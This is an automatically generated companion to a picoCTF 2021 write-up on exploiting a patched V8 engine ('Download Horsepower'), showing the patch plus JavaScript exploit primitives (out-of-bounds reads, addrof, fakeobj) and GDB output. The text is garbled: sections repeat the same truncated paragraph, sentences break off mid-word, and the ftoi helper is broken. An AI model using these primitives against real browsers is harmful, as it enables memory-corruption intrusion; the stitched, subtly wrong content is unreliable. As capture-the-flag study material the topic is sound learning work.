# picoCTF 2021 - Download Horsepower

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-571A7B1CC2014604`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/browser-exploitation/picoctf-2021-download-horsepower.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/picoctf-2021-download-horsepower.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** 

## Description

server.py is the same as in Kit Engine - send it a JS file, it gets run. Let's check the patch again: The only really relevant code is here: ArraySetHorsepower(js-implicit context: NativeContext, receiver: JSAny)(horsepower: JSAny): JSAny { try { const h: Smi = Cast&#x3C;Smi>(horsepower) otherwise End; const a: JSArray = Cast&#x3C;JSArray>(receiver) otherwise End; a.SetLength(h); } label End { Print("Improper attempt to set horsepower"); } return receiver; } macro SetLength(l: Smi) { this.length = l; } SimpleInstallFunction(isolate_, proto, "setHorsepower", Builtins::kArraySetHorsepower, 1, false); We can essentially set the length of an array by using .setHorsepower(). By setting it to a la

## Concept

server.py is the same as in Kit Engine - send it a JS file, it gets run. Let's check the patch again: The only really relevant code is here: ArraySetHorsepower(js-implicit context: NativeContext, receiver: JSAny)(horsepower: JSAny): JSAny { try { const h: Smi = Cast&#x3C;Smi>(horsepower) otherwise End; const a: JSArray = Cast&#x3C;JSArray>(receiver) otherwise End; a.SetLength(h); } label End { Print("Improper attempt to set horsepower"); } return receiver; } macro SetLength(l: Smi) { this.length = l; } SimpleInstallFunction(isolate_, proto, "setHorsepower", Builtins::kArraySetHorsepower, 1, false); We can essentially set the length of an array by using .setHorsepower(). By setting it to a la

## Objective

Reproduce the documented solution for picoCTF 2021 - Download Horsepower and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Analysis
- Understanding the Memory Layout
- Types and their Representation
- Complications while Grabbing Maps

## Tools

python, pwntools, gdb, file, git

## Phases

### analysis: Analysis

server.py is the same as in Kit Engine - send it a JS file, it gets run. Let's check the patch again: The only really relevant code is here: ArraySetHorsepower(js-implicit context: NativeContext, receiver: JSAny)(horsepower: JSAny): JSAny { try { const h: Smi = Cast&#x3C;Smi>(horsepower) otherwise End; const a: JSArray = Cast&#x3C;JSArray>(receiver) otherwise End; a.SetLength(h); } label End { Print("Improper attempt to set horsepower"); } return receiver; } macro SetLength(l: Smi) { this.length

Documented artifact:
diff --git a/BUILD.gn b/BUILD.gn
index 9482b977e3..6a3f1e2d0f 100644
--- a/BUILD.gn
+++ b/BUILD.gn
@@ -1175,6 +1175,7 @@ action("postmortem-metadata") {
 }
 
 torque_files = [
+  "src/builtins/array-horsepower.tq",
   "src/builtins/aggregate-error.tq",
   "src/builtins/array-at.tq",
   "src/builtins/array-copywithin.tq",
diff --git a/src/builtins/array-horsepower.tq b/src/builtins/array-horsepower.tq
new file mode 100644
index 0000000000..7ea53ca306
--- /dev/null
+++ b/src/builtins/array-horsepower.tq
@@ -0,0 +1,17 @@
+// Gotta go fast!!
+
+namespace array {
+
+transitioning javascript builtin
+ArraySetHorsepower(
+  js-implicit context: NativeContext, receiver: JSAny)(horsepower: JSAny): JSAny {
+    try {
+      const h: Smi = Cast(horsepower) otherwise End;
+      const a: JSArray = Cast(receiver) otherwise End;
+      a.SetLength(h);
+    } label End {
+        Print("Improper attempt to set horsepower");
+    }
+    return receiver;
+}
+}
\ No newline at end

**Expected:** return receiver; } macro SetLength(l: Smi) { this.

### analysis: Understanding the Memory Layout

Let's first try and check the OOB works as we expected. We're gonna create an exploit.js with the classic ftoi() and itof() functions: Then load up d8 under GDB. This version is a lot newer than the one from OOB-V8, so let's work out what is what.

```javascript
var buf = new ArrayBuffer(8);
var f64_buf = new Float64Array(buf);
var u64_buf = new Uint32Array(buf);

function ftoi(val) { // typeof(val) = float
    f64_buf[0] = val;
    return BigInt(u64_buf[0]) + (BigInt(u64_buf[1]) > 32n);
    return f64_buf[0];
}
```

**Expected:** $gdb d8
gef➤  run --allow-natives-syntax --shell exploit.js
d8> a = [1.5, 2.5]
[1.5, 2.5]
d8> %DebugPrint(a)
DebugPrint: 0xa5e08085179: [JSArray]
 - map: 0x0a5e082439f1  [FastProperties]
 - prototype: 0x0a5e0820ab61 
 - elements: 0x0a5e08085161  [PACKED_DOUBLE_ELEMENTS]
 - length: 2
 - properties: 0x0a5e0804222d 
 - All own properties (excluding elements): {
    0xa5e080446d1: [String] in ReadOnlySpace: #length: 0x0a5e0818215d  (const accessor descriptor), location: descriptor
 }
 - elements: 0x0a5e08085161  {
           0: 1.5
           1: 2.5
 }
0xa5e082439f1: [Map]
 - type: JS_ARRAY_TYPE
 - instance size: 16
 - inobject properties: 0
 - elements kind: PACKED_DOUBLE_ELEMENTS
 - unused property fields: 0
 - enum length: invalid
 - back pointer: 0x0a5e082439c9 
 - prototype_validity cell: 0x0a5e08182405 
 - instance descriptors #1: 0x0

### analysis: Types and their Representation

So, right of the bat there are some differences. For example, look at the first value 0x0804222d082439f1. What on earth is that? Well, if you have eagle eyes or are familiar with a new V8 feature called pointer compression, you may notice that it lines up with the properties and the map: map: 0x0a5e082439f1 &#x3C;Map(PACKED_DOUBLE_ELEMENTS)> [FastProperties] properties: 0x0a5e0804222d &#x3C;FixedArray[0]> Notice that the last 4 bytes are being stored in that value 0x0804222d082439f1 - the first

```javascript
gef➤  x/4gx 0x0a5e08085161-1
0xa5e08085160:	0x0000000408042a99	0x3ff8000000000000
0xa5e08085170:	0x4004000000000000	0x0804222d082439f1
```

### analysis: Complications while Grabbing Maps

This is a bit more complicated than in oob-v8, because of one simple fact: last time, we gained an addrof primitive using this: In our current scenario, you could argue that we can reuse this (with minor modifications) and get this: However, this does not work. Why? It's the difference between these two lines: In oob-v8, we noted that the function .oob() not only reads an index past the end, but it also returns it as a double. And that's the key difference - in this challenge, we can read past t

```javascript
var float_arr = [1.5, 2.5];
var map_float = float_arr.oob();

var initial_obj = {a:1};	// placeholder object
var obj_arr = [initial_obj];
var map_obj = obj_arr.oob();

function addrof(obj) {
    obj_arr[0] = obj;			// put desired obj for address leak into index 0
    obj_arr.oob(map_float);		// change to float map
    let leak = obj_arr[0];		// read address
    obj_arr.oob(map_obj);		// change back to object map, to prevent issues down the line
    return ftoi(leak);			// return leak as an integer
}
```

**Expected:** returns it as a double.

### analysis: Complications while Grabbing Maps (command 2)

This is a bit more complicated than in oob-v8, because of one simple fact: last time, we gained an addrof primitive using this: In our current scenario, you could argue that we can reuse this (with minor modifications) and get this: However, this does not work. Why? It's the difference between these two lines: In oob-v8, we noted that the function .oob() not only reads an index past the end, but it also returns it as a double. And that's the key difference - in this challenge, we can read past t

```javascript
var float_arr = [1.5, 2.5];
float_arr.setHorsepower(3);
var map_float = float_arr[2];

var initial_obj = {a:1};	// placeholder object
var obj_arr = [initial_obj];
obj_arr.setHorsepower(2);
var map_obj = obj_arr[1];

function addrof(obj) {
    obj_arr[0] = obj;			// put desired obj for address leak into index 0
    obj_arr[1] = map_float;		// change to float map
    let leak = obj_arr[0];		// read address
    obj_arr[1] = map_obj;		// change back to object map, to prevent issues down the line
    return ftoi(leak);			// return leak as an integer
}
```

**Expected:** returns it as a double.

### analysis: Complications while Grabbing Maps (command 3)

This is a bit more complicated than in oob-v8, because of one simple fact: last time, we gained an addrof primitive using this: In our current scenario, you could argue that we can reuse this (with minor modifications) and get this: However, this does not work. Why? It's the difference between these two lines: In oob-v8, we noted that the function .oob() not only reads an index past the end, but it also returns it as a double. And that's the key difference - in this challenge, we can read past t

```javascript
var map_obj = obj_arr.oob();
var map_obj = obj_arr[1];
```

**Expected:** returns it as a double.

### analysis: Aligning Memory

Let's create two arrays, one of floats and one of objects. We'll also grab the float map (which will also contain the properties pointer!) while we're at it. My initial thought was to create an array like this: And then I could slowly increment the index of float_arr, reading along in memory until we came across two 3.5 values in a row. I would then know that the location directly after was our desired object, making a reliable leak. Unfortunately, while debugging, it seems like mixed arrays are

```javascript
var float_arr = [1.5, 2.5];
float_arr.setHorsepower(50);
var float_map = float_arr[2];             // both map and properties

var initial_obj = {a:1};	          // placeholder object
var obj_arr = [initial_obj];
obj_arr.setHorsepower(50);
```

**Expected:** output, it looks very promising! The lower 4 bytes match up perfectly.

### analysis: Aligning Memory (command 2)

Let's create two arrays, one of floats and one of objects. We'll also grab the float map (which will also contain the properties pointer!) while we're at it. My initial thought was to create an array like this: And then I could slowly increment the index of float_arr, reading along in memory until we came across two 3.5 values in a row. I would then know that the location directly after was our desired object, making a reliable leak. Unfortunately, while debugging, it seems like mixed arrays are

```javascript
var obj_arr = [3.5, 3.5, initial_obj];
```

**Expected:** output, it looks very promising! The lower 4 bytes match up perfectly.

### analysis: Aligning Memory (command 3)

Let's create two arrays, one of floats and one of objects. We'll also grab the float map (which will also contain the properties pointer!) while we're at it. My initial thought was to create an array like this: And then I could slowly increment the index of float_arr, reading along in memory until we came across two 3.5 values in a row. I would then know that the location directly after was our desired object, making a reliable leak. Unfortunately, while debugging, it seems like mixed arrays are

```javascript
DebugPrint: 0x30e008085931: [JSArray]
 - map: 0x30e0082439f1  [FastProperties]
 - prototype: 0x30e00820ab61 
 - elements: 0x30e008085919  [PACKED_DOUBLE_ELEMENTS]
 - length: 50
 - properties: 0x30e00804222d 
 - All own properties (excluding elements): {
    0x30e0080446d1: [String] in ReadOnlySpace: #length: 0x30e00818215d  (const accessor descriptor), location: descriptor
 }
 - elements: 0x30e008085919  {
           0: 1.5
           1: 2.5
 }
DebugPrint: 0x30e008085985: [JSArray]
 - map: 0x30e008243a41  [FastProperties]
 - prototype: 0x30e00820ab61 
 - elements: 0x30e008085979  [PACKED_ELEMENTS]
 - length: 50
 - properties: 0x30e00804222d 
 - All own properties (excluding elements): {
    0x30e0080446d1: [String] in ReadOnlySpace: #length: 0x30e00818215d  (const accessor descriptor), location: descriptor
 }
 - elements: 0x30e008085979  {
           0: 0x30e00808594d 
 }

DebugPrint: 0x30e00808594d: [JS_OBJECT_TYPE]
 - map: 0x30e0082459f9  [FastProperties]
 - prototype: 0x30e008202f11 
 - elements: 0x30e00804222d  [HOLEY_ELEMENTS]
 - properties: 0x30e00804222d 
 - All own properties (excluding elements): {
    0x30e0080477ed: [String] in ReadOnlySpace: #a: 1 (const data field 0), location: in-object
 }
```

**Expected:** output, it looks very promising! The lower 4 bytes match up perfectly.

### analysis: A new fakeobj()

If we follow the same principle for fakeobj() : However, remember that pointer compression is a thing! We have to make sure the upper 4 bytes are consistent. This isn't too bad, as we can read it once and remember it for all future sets: And then fakeobj() becomes We can test this with the following code: If I run this, it does in fact print 1: {% hint style="info" %} I was as impressed as anybody that this actually worked, I can't lie. {% endhint %}

```javascript
function fakeobj(compressed_addr) {
    float_arr[12] = itof(compressed_addr);
    return obj_arr[0];
}
```

### analysis: A new fakeobj() (command 2)

If we follow the same principle for fakeobj() : However, remember that pointer compression is a thing! We have to make sure the upper 4 bytes are consistent. This isn't too bad, as we can read it once and remember it for all future sets: And then fakeobj() becomes We can test this with the following code: If I run this, it does in fact print 1: {% hint style="info" %} I was as impressed as anybody that this actually worked, I can't lie. {% endhint %}

```javascript
// store upper 4 bytes of leak
let upper = ftoi(float_arr[12]) & (0xffffffffn << 32n);
```

### analysis: A new fakeobj() (command 3)

If we follow the same principle for fakeobj() : However, remember that pointer compression is a thing! We have to make sure the upper 4 bytes are consistent. This isn't too bad, as we can read it once and remember it for all future sets: And then fakeobj() becomes We can test this with the following code: If I run this, it does in fact print 1: {% hint style="info" %} I was as impressed as anybody that this actually worked, I can't lie. {% endhint %}

```javascript
function fakeobj(compressed_addr) {
    float_arr[12] = itof(upper + compressed_addr);
    return obj_arr[0];
}
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/browser-exploitation/picoctf-2021-download-horsepower.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/browser-exploitation/picoctf-2021-download-horsepower.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
